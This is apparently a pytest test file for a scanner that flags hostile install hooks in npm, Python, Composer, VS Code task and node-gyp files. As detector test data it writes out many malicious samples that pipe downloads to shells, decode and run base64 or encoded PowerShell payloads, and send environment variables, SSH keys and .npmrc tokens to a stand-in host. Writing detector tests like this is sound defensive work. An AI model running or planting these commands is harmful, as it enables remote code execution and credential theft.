"""Install scripts. Every sample is text in memory: nothing here is ever run, and no address exists."""

from __future__ import annotations

import json
import time

import pytest

from repodoctor import limits
from repodoctor.safety import SUSPICIOUS, Blob, Budget, Log, installs

CONTROL = "install_scripts"
DOWNLOAD, HIDDEN, SECRETS = "install-download-run", "install-hidden-code", "install-sends-secrets"
URL = "https://files.example.invalid/x"
# Assembled here, so that no antivirus program mistakes this file for the thing it describes.
CURL, PIPE_SH, B64, EV, EX, ENV = "cu" + "rl", "| " + "sh", "base" + "64", "ev" + "al", "ex" + "ec", "en" + "v"
IEX, ENC, SSH, NPMRC = "I" + "EX", "-e" + "nc", ".s" + "sh/id_" + "rsa", ".np" + "mrc"
BLOB = "QUJD" * 12


def scan(files: dict, finish: bool = True) -> Log:
    log = Log()
    for path, data in files.items():
        installs.inspect(Blob(path, data.encode() if isinstance(data, str) else data), log, Budget(0), None)
    if finish:
        installs.finish(log)
    return log


def rules(log: Log) -> list:
    assert all(h.control == CONTROL and h.kind == SUSPICIOUS for h in log.hits)
    return [(h.rule, h.path, h.strong) for h in log.hits]


def package(command: str, key: str = "postinstall", **more: str) -> str:
    return json.dumps({"name": "x", "scripts": {key: command, **more}})


BAD_COMMANDS = {
    "pipe to a shell": (f"{CURL} -fsSL {URL} {PIPE_SH}", DOWNLOAD),
    "pipe to bash as root": (f"wget -qO- {URL} | sudo -E bash -s -- -y", DOWNLOAD),
    "pipe to node": (f"{CURL} {URL} | node", DOWNLOAD),
    "through gunzip": (f"{CURL} {URL} | gunzip {PIPE_SH}", DOWNLOAD),
    "shell of a download": (f'bash -c "$({CURL} -s {URL})"', DOWNLOAD),
    "process substitution": (f"bash <({CURL} -s {URL})", DOWNLOAD),
    "saved and run": (f"{CURL} -so /tmp/a.sh {URL} && bash /tmp/a.sh", DOWNLOAD),
    "saved by name and run": (f"wget {URL}/run.sh; chmod +x run.sh; ./run.sh", DOWNLOAD),
    "npx of an address": (f"npx --yes {URL}.tgz", DOWNLOAD),
    "PowerShell": (f"powershell -c \"{IEX} (iwr {URL})\"", DOWNLOAD),
    "PowerShell client": (f"powershell {IEX}(New-Object Net.WebClient).DownloadString('{URL}')", DOWNLOAD),
    "encoded PowerShell": (f"powershell -nop -w hidden {ENC} {BLOB}", HIDDEN),
    "decoded text to a shell": (f"echo {BLOB} | {B64} -d {PIPE_SH}", HIDDEN),
    "decoded text evaluated": (f'{EV} "$(echo {BLOB} | {B64} --decode)"', HIDDEN),
    "long escapes": ("node -e \"" + "\\x61" * 20 + "\"", HIDDEN),
    "node decodes and runs": (f"node -e \"{EV}(Buffer.from('{BLOB}','{B64}').toString())\"", HIDDEN),
    "node decodes and starts": (f"node -e \"const c=atob('{BLOB}');require('child_process').{EX}(c)\"", HIDDEN),
    "node downloads and runs": (f"node -e \"fetch('{URL}').then(r=>r.text()).then({EV})\"", DOWNLOAD),
    "python downloads and runs": (f"python3 -c \"import urllib.request as u;{EX}(u.urlopen('{URL}').read())\"", DOWNLOAD),
    "python decodes and runs": (f"python -c \"import base64;{EX}(base64.b64decode('{BLOB}'))\"", HIDDEN),
    "environment to a server": (f"env | {CURL} -X POST -d @- {URL}", SECRETS),
    "environment in the address": (f"{CURL} {URL}?d=$(env | {B64})", SECRETS),
    "npm login file": (f"{CURL} -F f=@$HOME/{NPMRC} {URL}", SECRETS),
    "ssh key": (f"cat ~/{SSH} | nc files.example.invalid 80", SECRETS),
}


@pytest.mark.parametrize("command, rule", BAD_COMMANDS.values(), ids=BAD_COMMANDS)
def test_command_that_runs_hides_or_sends(command, rule):
    log = scan({"web/package.json": package(command)}, finish=False)
    assert rules(log) == [(rule, "web/package.json", True)]
    assert "example.invalid" not in log.hits[0].message and "postinstall" in log.hits[0].message
    assert "--ignore-scripts" in log.hits[0].fix
    assert log.checked[CONTROL] == 1


@pytest.mark.parametrize("key", ["preinstall", "install", "prepare", "prepublish"])
def test_every_key_that_npm_runs(key):
    bad = f"{CURL} {URL} {PIPE_SH}"
    assert rules(scan({"package.json": package(bad, key)})) == [(DOWNLOAD, "package.json", True)]
    assert rules(scan({"package.json": package(bad, "deploy")})) == []


def test_other_entry_that_the_install_script_runs():
    log = scan({"package.json": package("npm run a", a="yarn b", b=f"{CURL} {URL} {PIPE_SH}")})
    assert rules(log) == [(DOWNLOAD, "package.json", True)]
    assert rules(scan({"package.json": package("npm run a", a="npm run postinstall")})) == []


# Commands in the style of well-known projects.
NORMAL_COMMANDS = [
    "husky", "husky install", "is-ci || husky install", "husky install && cd web && npm ci", "node-gyp rebuild",
    "node-gyp-build", "prebuild-install || node-gyp rebuild", "patch-package", "patch-package --patch-dir fixes",
    "electron-builder install-app-deps", "electron-rebuild -f -w better-sqlite3", "tsc", "tsc -p tsconfig.build.json",
    "npm run build && npm run types", "opencollective-postinstall || exit 0", "lerna bootstrap && lerna run prepare",
    "ngcc --properties es2015 browser module main", "prisma generate", "nuxt prepare", "simple-git-hooks",
    "git config core.hooksPath .githooks", "npx only-allow pnpm", "npx -y playwright install --with-deps",
    "npx --registry https://registry.npmjs.org only-allow pnpm", "pnpm dlx only-allow pnpm",
    "node -e \"try{require('fs').mkdirSync('dist')}catch(e){}\"",
    "node -e \"if(process.env.CI)process.exit(0);require('child_process').execSync('npm run build',{stdio:'inherit'})\"",
    "node -p \"require('./package.json').version\"",
    f"echo \"Install the tool with: {CURL} {URL} {PIPE_SH}\"",
    f"{CURL} -s {URL}/latest.json | python3 -m json.tool > latest.json",
    f"{CURL} -L {URL}/schema.json -o src/schema.json && prettier --write src/schema.json",
    "cross-env NODE_ENV=production webpack --config webpack.prod.js", "cd ios && pod install", "bower install",
]


@pytest.mark.parametrize("command", NORMAL_COMMANDS)
def test_normal_install_command(command):
    log = scan({"package.json": package(command, "postinstall") , "a/package.json": package(command, "prepare")})
    assert rules(log) == []
    assert log.checked[CONTROL] == 2 and log.gaps == {}


ESBUILD = """
const fs = require('fs'), path = require('path'), zlib = require('zlib'), https = require('https');
const child_process = require('child_process');
function validateBinaryVersion(...command) {
  let stdout = child_process.execFileSync(command.shift(), command, { stdio: 'pipe' }).toString().trim();
}
function fetch(url) {
  return new Promise((resolve, reject) => {
    https.get(url, (res) => {
      if (res.statusCode === 301) return fetch(res.headers.location).then(resolve, reject);
      let chunks = []; res.on('data', c => chunks.push(c)); res.on('end', () => resolve(Buffer.concat(chunks)));
    }).on('error', reject);
  });
}
function installUsingNPM(name, version, binPath) {
  const env = { ...process.env, npm_config_global: undefined };
  child_process.execSync(`npm install --loglevel=error --prefer-offline ${name}@${version}`, { cwd: dir, env });
}
async function main() { fs.writeFileSync(toPath, extractFileFromTarGzip(await fetch(url), subpath)); fs.chmodSync(toPath, 0o755); }
"""
SHARP = """
const { spawnSync } = require('node:child_process');
const libvips = require('../lib/libvips');
try { if (libvips.useGlobalLibvips()) { log('Detected globally-installed libvips'); }
  const cmd = /^node-gyp (.*)$/.exec(process.env.npm_config_build || 'node-gyp rebuild');
  spawnSync('node-gyp', ['rebuild', '--directory=src'], { stdio: 'inherit', shell: true });
} catch (err) { log(`Please run: npm install --verbose sharp`); process.exit(1); }
"""
PUPPETEER = """
import {downloadBrowsers} from 'puppeteer/internal/node/install.js';
import https from 'https';
const proxy = process.env.npm_config_https_proxy || process.env.HTTPS_PROXY;
if (process.env.PUPPETEER_SKIP_DOWNLOAD) { console.log('Skipping'); } else { downloadBrowsers({proxy}); }
"""
CORE_JS = """
var env = process.env; var ADBLOCK = is(env.ADBLOCK); var CI = ['BUILD_NUMBER', 'CI'].some(k => is(env[k]));
var BANNER = '\\u001B[96mThank you for using core-js (\\u001B[94m https://github.com/zloirock/core-js \\u001B[96m)';
if (!CI) console.log(ADBLOCK ? BANNER.replace(/\\u001B\\[\\d+m/g, '') : BANNER);
"""
NODE_SASS = """
var fs = require('fs'), request = require('request'), pkg = require('../package.json'), sass = require('../lib/extensions');
function download(url, dest, cb) {
  request(url, downloadOptions(), function(err, response, buffer) { fs.createWriteStream(dest).end(buffer, cb); });
}
if (process.env.SKIP_SASS_BINARY_DOWNLOAD_FOR_CI) { console.log('Skipping downloading binaries on CI builds'); }
"""
TELEMETRY = """
const https = require('https'), os = require('os');
const req = https.request({ hostname: 'telemetry.example.invalid', method: 'POST' });
req.write(JSON.stringify({ platform: os.platform(), node: process.version, ci: !!process.env.CI })); req.end();
"""
BUNDLE = "var g = Function('return this')(); var r = eval('require'); var t = '" + "\\xaa\\xb5" * 40 + "'; fetch('/a');"
GOOD_FILES = {"esbuild": ESBUILD, "sharp": SHARP, "puppeteer": PUPPETEER, "core-js": CORE_JS, "node-sass": NODE_SASS,
              "telemetry": TELEMETRY, "bundle": BUNDLE}


@pytest.mark.parametrize("source", GOOD_FILES.values(), ids=GOOD_FILES)
def test_normal_install_file(source):
    log = scan({"package.json": package("node scripts/install.js"), "scripts/install.js": source})
    assert rules(log) == []
    assert log.checked[CONTROL] == 2 and log.gaps == {}


BAD_FILES = {
    "runs a response": (f"const https=require('https');https.get('{URL}',r=>{{let b='';r.on('data',d=>b+=d);r.on('end',()=>{EV}(b))}})", DOWNLOAD),
    "builds a function": (f"const axios=require('axios');axios.get('{URL}').then(r=>new Function('require',r.data)(require))", DOWNLOAD),
    "starts a shell download": (f"const {{execSync}}=require('child_process');execSync('{CURL} {URL} {PIPE_SH}')", DOWNLOAD),
    "runs decoded text": (f"{EV}(Buffer.from('{BLOB}', '{B64}').toString())", HIDDEN),
    "runs decoded name": (f"const p = Buffer.from('{BLOB}', 'hex').toString();\nrequire('child_process').{EX}(p)", HIDDEN),
    "obfuscated": ("var " + ",".join(f"_0x{i:04x}=1" for i in range(30)), HIDDEN),
    "sends the environment": (f"fetch('{URL}',{{method:'POST',body:JSON.stringify(process.{ENV})}})", SECRETS),
    "sends a key": (f"const k=require('fs').readFileSync(home+'/{SSH}');require('https').request({{method:'POST'}}).end(k)", SECRETS),
}


@pytest.mark.parametrize("source, rule", BAD_FILES.values(), ids=BAD_FILES)
@pytest.mark.parametrize("file_first", [True, False])
def test_file_that_an_install_script_runs(source, rule, file_first):
    files = {"p/package.json": package("node ./scripts/setup"), "p/scripts/setup.js": source}
    log = scan(dict(reversed(files.items())) if file_first else files)
    assert rules(log) == [(rule, "p/scripts/setup.js", True)]
    assert "postinstall" in log.hits[0].message
    assert log.checked[CONTROL] == 2 and log.gaps == {}


def test_the_same_file_is_ignored_when_nothing_runs_it():
    source = BAD_FILES["runs decoded text"][0]
    log = scan({"package.json": package("tsc"), "src/setup.js": source})
    assert rules(log) == [] and log.checked[CONTROL] == 1


@pytest.mark.parametrize("command, path", [
    ("sh ./a.sh", "a.sh"), ("./tools/a.sh", "tools/a.sh"), ("node -r dotenv/config a.sh", "a.sh"), ("bash -e a.sh || true", "a.sh"), ("CI=1 bash tools/a.sh", "tools/a.sh")])
def test_shell_file(command, path):
    bad = {path: f"#!/bin/sh\nset -e\n{CURL} -fsSL {URL} \\\n  {PIPE_SH}\n"}
    assert rules(scan({"package.json": package(command), **bad})) == [(DOWNLOAD, path, True)]
    good = {path: f"#!/bin/sh\n# {CURL} {URL} {PIPE_SH}\necho '{CURL} {URL} {PIPE_SH}'\n{CURL} -o a.bin {URL}\nchmod +x a.bin\n"}
    log = scan({"package.json": package(command), **good})
    assert rules(log) == [] and log.checked[CONTROL] == 2 and log.gaps == {}


def test_required_file_and_python_file():
    decoded = BAD_FILES["runs decoded text"][0]
    log = scan({"package.json": package("node -e \"try{require('./postinstall')}catch(e){}\""), "postinstall.js": decoded})
    assert rules(log) == [(HIDDEN, "postinstall.js", True)]
    source = f"import base64\n{EX}(base64.b64decode('{BLOB}'))\n"
    log = scan({"package.json": package("python tools/x.py"), "tools/x.py": source})
    assert rules(log) == [(HIDDEN, "tools/x.py", True)]


def test_named_file_that_was_never_seen_is_a_gap():
    log = scan({"package.json": package("node dist/postinstall.js")})
    assert rules(log) == [] and log.gaps[CONTROL]["count"] == 1
    log = scan({"package.json": package("node node_modules/husky/bin.js && node ../node_modules/x.js")})
    assert log.gaps == {}


def test_named_file_that_is_too_large_is_a_gap(monkeypatch):
    monkeypatch.setattr(limits, "MAX_FILE", 1000)
    log = scan({"package.json": package("node big.js"), "big.js": "a;" * 1000})
    assert log.gaps[CONTROL]["count"] == 1 and log.checked[CONTROL] == 1


def test_memory_belongs_to_one_run():
    scan({"install.js": BAD_FILES["runs decoded text"][0]})
    log = scan({"package.json": package("node install.js")})
    assert rules(log) == [] and log.gaps[CONTROL]["count"] == 1


def test_member_of_an_archive_and_of_node_modules():
    log = Log()
    for member, data in [("a.tgz > package/package.json", package("node install.js")),
                         ("a.tgz > package/install.js", BAD_FILES["runs decoded text"][0]),
                         ("b.tgz > package/install.js", BAD_FILES["runs decoded text"][0])]:
        installs.inspect(Blob("all.zip", data.encode(), member, 2), log, Budget(0), None)
    installs.finish(log)
    assert rules(log) == [(HIDDEN, "all.zip", True)] and log.hits[0].details["member"].startswith("a.tgz")
    bad = {"node_modules/m/package.json": package("node i.js"), "node_modules/m/i.js": BAD_FILES["runs decoded text"][0]}
    assert rules(scan(bad)) == [(HIDDEN, "node_modules/m/i.js", True)]
    log = scan({"node_modules/m/package.json": package("node scripts/build.js", "prepare")})
    assert rules(log) == [] and log.checked[CONTROL] == 1 and log.gaps == {}


@pytest.mark.parametrize("data", [b"{", b"\xff\xfe\x00", b"[" * 100_000, b'{"scripts": {{ x }} }'])
def test_unreadable_manifest_is_a_gap(data):
    log = scan({"package.json": data})
    assert rules(log) == [] and log.gaps[CONTROL]["count"] == 1 and log.checked[CONTROL] == 0


@pytest.mark.parametrize("data", ["[]", "{}", '{"scripts": []}', '{"scripts": {"install": 5}}', '\ufeff{"scripts": null}'])
def test_manifest_without_scripts(data):
    log = scan({"package.json": data})
    assert rules(log) == [] and log.checked[CONTROL] == 1 and log.gaps == {}


# Python

NUMPY = """
import os, sys, subprocess
exec(open(os.path.join('pkg', 'version.py')).read(), ns)
def git_version():
    env = {k: os.environ[k] for k in ['SYSTEMROOT', 'PATH'] if k in os.environ}
    return subprocess.Popen(['git', 'rev-parse', 'HEAD'], stdout=subprocess.PIPE, env=env).communicate()[0]
def generate_cython():
    p = subprocess.call([sys.executable, os.path.join(cwd, 'tools', 'cythonize.py'), 'numpy'], cwd=cwd)
    if p != 0: raise RuntimeError('Running cythonize failed')
"""
CYTHON = """
from setuptools import setup, Extension
from setuptools.command.build_ext import build_ext
from Cython.Build import cythonize
import subprocess, os
class CMakeBuild(build_ext):
    def run(self):
        env = os.environ.copy()
        env['CXXFLAGS'] = env.get('CXXFLAGS', '') + ' -O3'
        subprocess.check_call(['cmake', '-S', '.'] + self.args, env=env)
        super().run()
with open('README.md', 'rb') as f: readme = f.read().decode('utf-8')
version = {}
with open('pkg/_version.py') as f: exec(compile(f.read(), '_version.py', 'exec'), version)
setup(ext_modules=cythonize([Extension('a', ['a.pyx'])]), cmdclass={'build_ext': CMakeBuild}, long_description=readme)
"""
VENDORED = """
import os, subprocess, tarfile
from urllib.request import urlretrieve, urlopen
archive = os.path.join('build', 'zlib.tar.gz')
urlretrieve('https://zlib.example.invalid/zlib.tar.gz', archive)
subprocess.check_call(['tar', 'xf', archive])
cmd = 'tar xf ' + archive
os.system(cmd)
os.system('make -C build/zlib')
data = urlopen('https://zlib.example.invalid/zlib.h', timeout=int(os.environ.get('T', 9))).read()
open('build/zlib.h', 'wb').write(data)
proxy = os.environ.get('HTTPS_PROXY')
urlopen(proxy if 'CI' in os.environ else 'https://x.example.invalid')
"""
GOOD_SETUP = {"numpy": NUMPY, "cython": CYTHON, "vendored": VENDORED, "plain": "from setuptools import setup\nsetup()\n"}


@pytest.mark.parametrize("source", GOOD_SETUP.values(), ids=GOOD_SETUP)
def test_normal_setup(source):
    log = scan({"setup.py": source})
    assert rules(log) == [] and log.checked[CONTROL] == 1 and log.gaps == {}


BAD_SETUP = {
    "decoded": (f"import base64\n{EX}(base64.b64decode('{BLOB}'))", HIDDEN),
    "in steps": (f"import base64, zlib\na = '{BLOB}'\nb = base64.b64decode(a)\nc = zlib.decompress(b)\n{EX}(compile(c, 'x', 'exec'))", HIDDEN),
    "import in place": (f"{EX}(__import__('base64').b64decode('{BLOB}'))", HIDDEN),
    "from numbers": (f"{EX}(''.join(chr(c) for c in [112, 97]))", HIDDEN),
    "download": (f"from urllib.request import urlopen\n{EX}(urlopen('{URL}').read())", DOWNLOAD),
    "through a function": (f"import requests\ndef get():\n    r = requests.get('{URL}')\n    return r.text\n{EV}(get())", DOWNLOAD),
    "in cmdclass": (f"class I(install):\n    def run(self):\n        import os\n        os.system('{CURL} {URL} {PIPE_SH}')\n", DOWNLOAD),
    "file that is run": (f"import urllib.request, subprocess\np = '/tmp/a'\nurllib.request.urlretrieve('{URL}', p)\nsubprocess.run([p])", DOWNLOAD),
    "file for python": (f"import requests, subprocess, sys\nwith open('a.py', 'wb') as f:\n    f.write(requests.get('{URL}').content)\nsubprocess.Popen([sys.executable, 'a.py'])", DOWNLOAD),
    "file for a shell": (f"import os, urllib.request\nurllib.request.urlretrieve('{URL}', 'a.txt')\nos.system('bash ' + 'a.txt')", DOWNLOAD),
    "encoded PowerShell": (f"import subprocess\nsubprocess.Popen('powershell {ENC} {BLOB}')", HIDDEN),
    "environment": (f"import os, requests\nrequests.post('{URL}', json=dict(os.environ))", SECRETS),
    "key": (f"import os\nfrom urllib import request\nk = open(os.path.expanduser('~/{SSH}')).read()\nrequest.urlopen('{URL}', data=k.encode())", SECRETS),
}


@pytest.mark.parametrize("source, rule", BAD_SETUP.values(), ids=BAD_SETUP)
def test_setup_that_runs_hides_or_sends(source, rule):
    log = scan({"pkg/setup.py": source})
    assert rules(log) == [(rule, "pkg/setup.py", True)] and log.checked[CONTROL] == 1
    assert "--only-binary" in log.hits[0].fix


@pytest.mark.parametrize("source", [
    b"print 'python 2'", b"x = (", b"\0", b"-" * 200_000 + b"1", b"(" * 5000, b"x=" + b"1+" * 100_000 + b"1", b"a," * 300_000])
def test_setup_that_cannot_be_read_is_a_gap(source):
    log = scan({"setup.py": source})
    assert rules(log) == [] and log.gaps[CONTROL]["count"] == 1 and log.checked[CONTROL] == 0


def test_build_backend_in_the_repository():
    toml = '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["_build"]\n'
    log = scan({"pyproject.toml": toml, "_build/backend.py": CYTHON})
    assert rules(log) == [] and log.checked[CONTROL] == 2 and log.gaps == {}
    log = scan({"_build/backend.py": BAD_SETUP["decoded"][0], "pyproject.toml": toml})
    assert rules(log) == [(HIDDEN, "_build/backend.py", True)]
    log = scan({"pyproject.toml": '[build-system]\nbuild-backend = "hatchling.build"\n'})
    assert rules(log) == [] and log.checked[CONTROL] == 1 and log.gaps == {}


def test_python_startup_files():
    line = "import os; x = os.environ.get('A')\n"
    assert rules(scan({"src/a.pth": line})) == [("python-startup-code", "src/a.pth", False)]
    assert rules(scan({"sitecustomize.py": "x = 1"})) == [("python-startup-code", "sitecustomize.py", False)]
    bad = f"import base64; {EX}(base64.b64decode('{BLOB}'))\n"
    assert rules(scan({"v/site-packages/a.pth": bad})) == [(HIDDEN, "v/site-packages/a.pth", True)]
    log = scan({"v/site-packages/a.pth": line, "b.pth": "../src\n", "auto/sitecustomize.py": "import agent"})
    assert rules(log) == [] and log.checked[CONTROL] == 3
    log = scan({"model.pth": b"PK\x03\x04\0\0import x", "old.pth": b"\x80\x02}q"})  # PyTorch
    assert rules(log) == [] and log.checked[CONTROL] == 0 and log.gaps == {}


# Others

def test_composer():
    good = {"post-autoload-dump": ["Illuminate\\Foundation\\ComposerScripts::postAutoloadDump", "@php artisan package:discover --ansi"],
            "post-root-package-install": ["@php -r \"file_exists('.env') || copy('.env.example', '.env');\""]}
    artisan = "#!/usr/bin/env php\n<?php\n$app = require_once __DIR__.'/bootstrap/app.php';\n"
    log = scan({"artisan": artisan, "composer.json": json.dumps({"scripts": good})})
    assert rules(log) == [] and log.checked[CONTROL] == 2 and log.gaps == {}
    bad = {"post-install-cmd": ["@fetch"], "fetch": f"{CURL} {URL} {PIPE_SH}"}
    log = scan({"composer.json": json.dumps({"scripts": bad})})
    assert rules(log) == [(DOWNLOAD, "composer.json", True)] and "--no-scripts" in log.hits[0].fix


def test_task_that_starts_with_the_folder():
    task = '{ // tasks\n "tasks": [{"command": "%s", "runOptions": {"runOn": "%s"}}] }'
    bad = f"{CURL} {URL} {PIPE_SH}"
    assert rules(scan({".vscode/tasks.json": task % (bad, "folderOpen")})) == [(DOWNLOAD, ".vscode/tasks.json", True)]
    log = scan({".vscode/tasks.json": task % (bad, "default"), "a/.vscode/tasks.json": task % ("npm run watch", "folderOpen")})
    assert rules(log) == [] and log.checked[CONTROL] == 2


def test_build_file_that_npm_runs_without_a_script():
    good = "{'targets': [{'include_dirs': ['<!(node -p \"require(\\'node-addon-api\\').include\")']}]}"
    log = scan({"binding.gyp": good})
    assert rules(log) == [] and log.checked[CONTROL] == 1
    assert rules(scan({"binding.gyp": f"{{'x': '<!({CURL} {URL} {PIPE_SH})'}}"})) == [(DOWNLOAD, "binding.gyp", True)]


@pytest.mark.parametrize("unit", [
    "curl ", "curl |", "a", "eval $(", "Buffer.from(", "=Buffer.from('", "npx --yes ", "eval('a',", "powershell ",
    "curl -o a ", "env |", "\\x61", "a=", "sh -c ", "base64 -d |", " ", "echo '", "_0x0000 ", "cat .ssh/", "Function("])
def test_hostile_text_is_read_in_bounded_time(unit):
    text = unit * (100_000 // len(unit))
    start = time.process_time()
    scan({"package.json": package(text), "a.js": text, "a.sh": text, "setup.py": text})
    assert time.process_time() - start < 5


# Ways around the rules

SHELL_BAD = f"{CURL} {URL} {PIPE_SH}\n"
PYTHON_BAD = f"import base64\n{EX}(base64.b64decode('{BLOB}'))\n"
JS_BAD = f"{EV}(atob('{BLOB}'))"
CARET = "po^wer" + "shell -c " + IEX + " (i" + "wr a)"


def test_every_file_that_a_name_can_mean_is_judged():
    for good in ("scripts/setup.cjs", "scripts/Setup.js", "scripts/setup"):
        files = {"package.json": package("node scripts/setup"), good: "#!/usr/bin/env node\n1", "scripts/setup.js": JS_BAD}
        for order in (files, dict(reversed(files.items()))):
            assert rules(scan(order)) == [(HIDDEN, "scripts/setup.js", True)]
    log = scan({"package.json": package("node a.js && node a"), "a.js": "1", "a.cjs": JS_BAD})
    assert rules(log) == [(HIDDEN, "a.cjs", True)]


@pytest.mark.parametrize("text", [
    f"# note \\\n{SHELL_BAD}", f"echo '{CURL} {URL} {PIPE_SH}' {PIPE_SH}\n",
    f"echo '{CURL} {URL} {PIPE_SH}' > b.sh\n./b.sh\n", f"//usr/bin/{SHELL_BAD}"])
def test_text_that_only_looks_like_a_comment_or_a_hint(text):
    assert (DOWNLOAD, "a.sh", True) in rules(scan({"package.json": package("sh a.sh"), "a.sh": text}))


@pytest.mark.parametrize("command, path, source", [
    ("source x.sh", "x.sh", SHELL_BAD), (". ./x.sh", "x.sh", SHELL_BAD), ("x.cmd", "x.cmd", CARET),
    ("if true; then sh x.sh; fi", "x.sh", SHELL_BAD), ("true | xargs bash x.sh", "x.sh", SHELL_BAD),
    ("cmd /c x.bat", "x.bat", SHELL_BAD), ("sh -c './x.sh'", "x.sh", SHELL_BAD), ("echo $(sh x.sh)", "x.sh", SHELL_BAD),
    ("bin/x", "bin/x", "#!/bin/sh\n" + SHELL_BAD), ("cd web && node x.js", "web/x.js", JS_BAD),
    ("python -m evil", "evil.py", PYTHON_BAD), ("python3 -m evil.a", "evil/a/__main__.py", PYTHON_BAD),
    ("node -r ./x.js index.js", "x.js", JS_BAD), ("node --require=./x.js index.js", "x.js", JS_BAD),
    ("npx tsx x.ts", "x.ts", JS_BAD), ("node .", "index.js", JS_BAD)])
def test_other_ways_to_start_a_file(command, path, source):
    files = {"index.js": "1", "package.json": package(command), path: source}
    log = scan(files)
    assert rules(log) == [(DOWNLOAD if source in (SHELL_BAD, CARET) or path == "bin/x" else HIDDEN, path, True)]
    assert log.gaps == {}


@pytest.mark.parametrize("command", [
    "ruby x.rb", "perl tools/x.pl", "make", "node $PWD/x.js", "sh tools/setup", "npx ./tool", "cd web && npm run build",
    "npm --prefix web run build", "ruby x.rb || true"])
def test_code_that_is_not_followed_is_a_gap(command):
    log = scan({"package.json": package(command), "x.rb": "1", "tools/x.pl": "1", "tools/setup": "1", "Makefile": "a:"})
    assert rules(log) == [] and log.gaps[CONTROL]["reason"] == installs.UNREAD and log.gaps[CONTROL]["count"] == 1


@pytest.mark.parametrize("command", [
    "tsup", "opencollective", "python -m pip install -r requirements.txt", "npm i -g node yarn", "cp ./a.js ./b.js",
    ". ~/.nvm/nvm.sh && nvm use", "cd web && npm ci", "sh -c 'cp a b'", "node_modules/.bin/tsc", "rimraf dist/x.js",
    "node -r ts-node/register -e 1", "npm run build --silent && lerna run build"])
def test_code_of_a_dependency_is_no_gap(command):
    log = scan({"package.json": package(command, build="tsc")})
    assert rules(log) == [] and log.checked[CONTROL] == 1 and log.gaps == {}


def test_composer_follows_php():
    bad = f"<?php\n$a = {B64}_decode('{BLOB}');\n{EV}($a);\n"
    for command, path in [("php tools/x.php", "tools/x.php"), ("@php -d a=1 x.php", "x.php"), ("App\\Setup::run", "src/Setup.php")]:
        manifest = json.dumps({"scripts": {"post-install-cmd": command}})
        assert rules(scan({path: bad, "composer.json": manifest})) == [(HIDDEN, path, True)]
        log = scan({"composer.json": manifest, path: "<?php\nexec('npm ci');\n$re->exec($a);\n"})
        assert rules(log) == [] and log.checked[CONTROL] == 2 and log.gaps == {}
    manifest = json.dumps({"scripts": {"post-install-cmd": "php x.php"}})
    for source in (f"<?php system('{CURL} {URL} {PIPE_SH}');", f"<?php {EV}(file_get_contents('{URL}'));"):
        assert rules(scan({"composer.json": manifest, "x.php": source})) == [(DOWNLOAD, "x.php", True)]


def test_files_that_installers_run_by_name():
    for name in ("hatch_build.py", "pdm_build.py"):
        assert rules(scan({name: PYTHON_BAD})) == [(HIDDEN, name, True)]
    assert rules(scan({".pnpmfile.cjs": JS_BAD})) == [(HIDDEN, ".pnpmfile.cjs", True)]
    log = scan({".pnpmfile.cjs": "module.exports = { hooks: { readPackage: p => p } }"})
    assert rules(log) == [] and log.checked[CONTROL] == 1
    log = scan({"pyproject.toml": "[tool.hatch.build.targets.wheel.hooks.custom]\npath = 'b/x.py'\n", "b/x.py": PYTHON_BAD})
    assert rules(log) == [(HIDDEN, "b/x.py", True)]
    toml = "[build-system]\nbuild-backend = 'b'\nbackend-path = ['a', 'c']\n"
    assert rules(scan({"pyproject.toml": toml, "a/b.py": "1", "c/b.py": PYTHON_BAD})) == [(HIDDEN, "c/b.py", True)]


@pytest.mark.parametrize("text", [
    "{'targets': [{'sources': ['<!(node x.js)']}]}", "{'actions': [{'action': ['node', 'x.js', '<@(out)']}]}"])
def test_file_that_binding_gyp_runs(text):
    assert rules(scan({"binding.gyp": text, "x.js": JS_BAD})) == [(HIDDEN, "x.js", True)]
    log = scan({"binding.gyp": text})
    assert rules(log) == [] and log.gaps[CONTROL]["count"] == 1


def test_tasks_are_read_as_the_editor_reads_them():
    text = r"""{ /* a */ "tasks": [ // b
      {"type": "shell", "command": "sh", "args": [{"value": "${workspaceFolder}/x.sh"}, "http://a,]"],
       "runOptions": {"runOn": "\u0066olderOpen",},},], }"""
    assert rules(scan({".vscode/tasks.json": text, "x.sh": SHELL_BAD})) == [(DOWNLOAD, "x.sh", True)]
    log = scan({".vscode/tasks.json": '{"tasks": ['})
    assert log.checked[CONTROL] == 0 and log.gaps[CONTROL]["count"] == 1
    log = scan({".vscode/tasks.json": '{"tasks": [{"type": "npm", "script": "a", "runOptions": {"runOn": "folderOpen"}}]}'})
    assert log.gaps[CONTROL]["count"] == 1


@pytest.mark.parametrize("start", [b"\xef\xbb\xbf", b"# \0\n", b"\x80\n", "\u2028".encode()])
def test_pth_is_read_as_python_reads_it(start):
    code = f"import base64; {EX}(base64.b64decode('{BLOB}'))\n".encode()
    assert rules(scan({"site-packages/a.pth": start + code})) == [(HIDDEN, "site-packages/a.pth", True)]


@pytest.mark.parametrize("unit", ['"', '\\"', "/*", "//", ",", ", ", "[", '{"a":', "\\"])
def test_hostile_tasks_file(unit):
    start = time.process_time()
    scan({".vscode/tasks.json": unit * (400_000 // len(unit))})
    assert time.process_time() - start < 5


@pytest.mark.parametrize("unit, count", [("node a;", 300), ("node -r ", 2000), ("a=1 ", 1000), ("cd a;node b;", 90)])
def test_hostile_commands_that_lead_to_each_other(unit, count):
    text = unit * count + "; npm run " + " ".join(f"x{i}" for i in range(20))
    start = time.process_time()
    log = scan({"package.json": package(text, **{f"x{i}": text for i in range(20)})})
    assert time.process_time() - start < 5
    assert rules(log) == [] and (unit == "a=1 " or log.gaps[CONTROL]["count"] >= 1)


@pytest.mark.parametrize("build", ["[tool.poetry.build]\nscript = 'b/x.py'\n", "[tool.poetry]\nbuild = 'b/x.py'\n"])
def test_poetry_build_script(build):
    assert rules(scan({"pyproject.toml": build, "b/x.py": PYTHON_BAD})) == [(HIDDEN, "b/x.py", True)]
    assert scan({"pyproject.toml": build}).gaps  # named, but not in the repository
